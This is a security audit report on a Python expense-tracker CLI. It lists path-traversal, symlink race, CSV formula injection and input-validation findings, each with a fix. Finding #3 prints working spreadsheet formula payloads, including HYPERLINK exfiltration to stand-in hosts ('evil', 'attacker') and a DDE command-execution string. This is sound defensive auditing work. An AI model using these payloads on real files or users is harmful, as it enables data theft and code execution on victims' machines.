# Security Report — expense-tracker

## Summary
- Files reviewed: 3 (`src/commands.py`, `src/expense_tracker.py`, `src/storage.py`)
- Findings by severity:
  - CRITICAL: 0
  - HIGH: 1
  - MEDIUM: 2
  - LOW: 2
  - INFO: 0
- Overall verdict: **NEEDS_FIX**

> The path-traversal fix in `export_to_file` is **incomplete**: the `str.startswith` containment check has a well-known prefix-collision bypass that I reproduced locally. The fix must be replaced with `Path.is_relative_to()` (or equivalent) before this code is considered safe.

---

## Findings

### Finding #1 — Path traversal bypass via prefix collision in `export_to_file`
- **Severity**: HIGH
- **Category**: Path Traversal (CWE-22)
- **File:Line**: `src/commands.py:111-114`
- **Code**:
  ```python
  allowed_root = Path.cwd().resolve()
  output = Path(filepath).resolve()
  if not str(output).startswith(str(allowed_root)):
      raise ValueError(f"Export path '{filepath}' is outside the allowed directory '{allowed_root}'")
  output.parent.mkdir(parents=True, exist_ok=True)
  ```
- **Vulnerability**: Containment is validated with `str.startswith`, which performs **textual** prefix matching, not **path-component** matching. Any sibling directory whose name shares a prefix with `allowed_root` will pass the check.
- **Exploit scenario**: Suppose the process runs from `/opt/app`. Attacker supplies `filepath = "../app-evil/payload.csv"`. After `resolve()` the path becomes `/opt/app-evil/payload.csv`, which `startswith("/opt/app")` returns `True` for — so the check passes. Furthermore, because `output.parent.mkdir(parents=True, exist_ok=True)` is then called, the attacker can **create arbitrary directories** outside the intended root (e.g. `/opt/app-evil/...`). I reproduced the bypass locally:
  ```
  allowed_root = /private/tmp/sec_test/foo
  output       = /private/tmp/sec_test/foobar/evil.csv
  str.startswith → True  (vulnerable)
  is_relative_to → False (correct)
  ```
- **Remediation**: Replace the textual prefix check with a proper path-containment primitive. Use `Path.is_relative_to(allowed_root)` (Python ≥ 3.9) or `try: output.relative_to(allowed_root)` + `except ValueError:`. Both compare path components, not strings, and reject the prefix-collision case. Equivalent low-level alternative: ensure `str(allowed_root) + os.sep` is the prefix (append the path separator) before doing `startswith`. Additionally, consider validating the path **before** calling `mkdir`, which is already done — keep that ordering.
- **References**: CWE-22 (Path Traversal), OWASP A01:2021 (Broken Access Control). See also Python docs: [`Path.is_relative_to`](https://docs.python.org/3/library/pathlib.html#pathlib.PurePath.is_relative_to).

---

### Finding #2 — Symlink-aware traversal still possible inside `allowed_root`
- **Severity**: MEDIUM
- **Category**: Path Traversal / TOCTOU (CWE-59 — Link Following)
- **File:Line**: `src/commands.py:111-116`
- **Code**:
  ```python
  allowed_root = Path.cwd().resolve()
  output = Path(filepath).resolve()
  if not str(output).startswith(str(allowed_root)):
      raise ValueError(...)
  output.parent.mkdir(parents=True, exist_ok=True)
  with open(output, "w", newline="") as f:
  ```
- **Vulnerability**: `Path.resolve()` is called once, at validation time. Between that resolution and the subsequent `open()`, an attacker with **write access to any directory under `cwd`** can swap a normal subdirectory for a symlink pointing outside `allowed_root`. The next `open(output, "w")` follows the symlink and writes arbitrary contents to the attacker-chosen location (TOCTOU race). Even without a race, if a symlink already exists *inside* `allowed_root` pointing outside it, `output.resolve()` will resolve **through** the symlink, so a path that legitimately lives at e.g. `cwd/exports/expenses.csv` where `cwd/exports` is a symlink to `/etc` will pass containment because the resolved target is `/etc/expenses.csv`, which fails containment — so that direction is safe. The **TOCTOU** between resolve and open remains.
- **Exploit scenario**: A local attacker who can create files under the working directory waits until just before the `open()` call, then replaces `output.parent` with a symlink to `/etc/cron.d/`. The CSV is written to a privileged location with attacker-controlled contents (description and category fields). On a single-user CLI tool this is low risk, but if the tool is ever run from a writable shared directory (e.g. `/tmp` in a multi-user box, a CI runner) the attack is realistic.
- **Remediation**: Open the file with `O_NOFOLLOW`-equivalent semantics on the **final** path component, or `os.open(..., os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW)` and then wrap in a file object. Alternatively, resolve `output.parent` once, open the directory fd (`os.open(parent, os.O_DIRECTORY)`) and then `os.openat(parent_fd, basename, O_NOFOLLOW)` to defeat the swap. At minimum, document the trust model (run only from a directory the user controls).
- **References**: CWE-59 (Link Following), CWE-367 (TOCTOU Race Condition).

---

### Finding #3 — CSV injection (formula injection) on export
- **Severity**: MEDIUM
- **Category**: Injection / Output Encoding (CWE-1236)
- **File:Line**: `src/commands.py:117-120`
- **Code**:
  ```python
  writer.writerow(["id", "description", "amount", "category"])
  for e in expenses:
      writer.writerow([e["id"], e["description"], e["amount"], e["category"]])
  ```
- **Vulnerability**: `description` and `category` are written verbatim to CSV. If a user supplied a value beginning with `=`, `+`, `-`, `@`, tab, or CR (e.g. `=HYPERLINK("http://attacker/?x="&A1,"click")` or `=cmd|'/c calc'!A1`), opening the CSV in Excel/LibreOffice/Google Sheets will execute the formula in the victim's spreadsheet context — credential exfiltration via `WEBSERVICE`/`HYPERLINK`, or RCE on legacy Excel via DDE.
- **Exploit scenario**: The tracker is single-user, but if the exported CSV is **shared** (emailed to an accountant, opened by HR, uploaded to a corporate tracker), the attacker (who controlled `description` at `add` time) can pivot into the recipient's spreadsheet application. Example payload at `add`:
  ```
  python3 expense_tracker.py add '=HYPERLINK("http://evil/?c="&A1,"Click for receipt")' 3.50
  ```
  When the victim opens the CSV, the formula resolves on click and exfiltrates the row.
- **Remediation**: Sanitize every cell that starts with one of `= + - @ \t \r` by prefixing a single quote (`'`) or by wrapping the value in double quotes with the leading character escaped. OWASP recommends prepending `'`. Apply at write time to every string field; do not store the prefix in the JSON DB.
- **References**: CWE-1236 (Improper Neutralization of Formula Elements in a CSV File), OWASP "CSV Injection".

---

### Finding #4 — Untrusted JSON deserialization without schema validation
- **Severity**: LOW
- **Category**: Missing Input Validation / Insecure Deserialization (CWE-20, CWE-502 — low severity here because `json.load` doesn't instantiate arbitrary types)
- **File:Line**: `src/storage.py:18-20`
- **Code**:
  ```python
  if db_path.exists():
      with open(db_path) as f:
          return json.load(f)
  ```
- **Vulnerability**: `load_expenses` trusts the DB file's structure absolutely. A corrupted, manually edited, or malicious DB file (e.g. an attacker who can write to `~/.expense_tracker.json` or supplies `--db /path/to/evil.json`) can cause downstream `KeyError`, `TypeError`, or **logic abuse**: e.g. a record where `"id"` is a string, where `"amount"` is a list, where keys collide, or where the file is a top-level object instead of a list. The `delete_expense`, `summary`, and `export_to_file` paths all assume the schema is intact and will raise unhandled exceptions on malformed data; `summary` performs arithmetic on `e["amount"]` with no type check.
- **Exploit scenario**: Limited — local file write is required, and the worst case is a crash. No RCE because `json.load` only produces builtin types. Still, an attacker who can poison the DB could cause denial-of-service (the tool crashes on every run) or inflate expense totals by writing absurd amounts that are silently consumed by `summary`.
- **Remediation**: Validate the loaded structure: assert top-level is `list`, each entry has the expected keys with the expected types and finite numeric `amount`. Either roll a small validator or adopt `pydantic`/`dataclasses` + `from_dict`. Reject malformed entries with a clear error rather than propagating `KeyError`.
- **References**: CWE-20 (Improper Input Validation), CWE-502 (Insecure Deserialization — low rank for JSON).

---

### Finding #5 — Missing input range/type guards on `amount` and `description`
- **Severity**: LOW
- **Category**: Missing Validation (CWE-20)
- **File:Line**: `src/commands.py:9-36` (`add_expense`)
- **Code**:
  ```python
  def add_expense(description: str, amount: float, category: str = "general", ...):
      ...
      expense = {"id": expense_id, "description": description, "amount": amount, "category": category}
  ```
- **Vulnerability**: No bounds on `amount` (accepts `nan`, `inf`, negative, or astronomically large floats), no length cap on `description`/`category`, no character filtering. While `argparse type=float` will reject non-numeric input at CLI, programmatic callers (and the tests being authored next) can pass anything. NaN poisoning corrupts `summary`: once any record has `amount = nan`, total/average become `nan` permanently.
- **Exploit scenario**: An attacker who can call `add_expense` programmatically inserts `amount=float("nan")`. From that point on, `summary` returns `nan` for every total — a denial-of-correctness against the tool's primary feature. Also, an unbounded `description` (say, 100 MB) bloats the JSON DB and causes write/read DoS.
- **Remediation**: Validate inputs at the API boundary: `isfinite(amount)`, `amount >= 0`, `len(description) <= some_cap`, allowed character class for `category` (e.g. `^[a-zA-Z0-9_-]{1,32}$`). Raise `ValueError` early with a clear message; the CLI already converts `ValueError` to exit code 1 for `export`, extend the same pattern to `add`.
- **References**: CWE-20, CWE-1284 (Improper Validation of Specified Quantity in Input).

---

## Non-findings (intentionally noted)

- **`src/expense_tracker.py:91-96` — bare `except ValueError` looks like over-broad catch**, but it is correctly scoped to the security-validation exception raised by `export_to_file` and reports it to the user via stderr-equivalent stdout with `sys.exit(1)`. No leak of internal stack traces. Safe.
- **`src/expense_tracker.py:42` — `expense_id` is `type=int`** at argparse layer, so `delete_expense` is not exposed to type confusion via the CLI. The new lookup-by-id loop iterates expenses safely; no DoS risk for realistic DB sizes.
- **`src/commands.py:88,91` — division now guarded** by `if ... > 0 else 0.0`. No division-by-zero, no information disclosure, no float-precision exploit relevant here.
- **`src/storage.py:31-33` — `save_expenses` uses `mkdir(parents=True, exist_ok=True)` on the DB file's parent**. This is on a trusted, non-user-controlled path (`--db` is operator-supplied, not attacker-supplied in this threat model), so unlike `export_to_file` it is not a traversal sink.
- **`subprocess`, `eval`, `exec`, `pickle`, `yaml.load`** — none present in changed files (verified by `grep`). Injection surface limited to the CSV writer (covered in Finding #3).
- **`requirements.txt`** — only `pytest`, `pytest-cov`, `ruff`; all dev-only, recent, no known active CVE that affects this codebase at runtime.
- **Hardcoded secrets** — none found.
- **Crypto** — no cryptographic operations in scope.

---

## References
- `fix-summary.md` — list of changed files and applied fixes
- CWE-22 — Path Traversal
- CWE-59 — Link Following
- CWE-1236 — CSV Formula Injection
- CWE-20 — Improper Input Validation
- CWE-367 — TOCTOU Race Condition
- OWASP A01:2021 (Broken Access Control), OWASP "CSV Injection" cheat sheet
- Python docs — `pathlib.PurePath.is_relative_to`
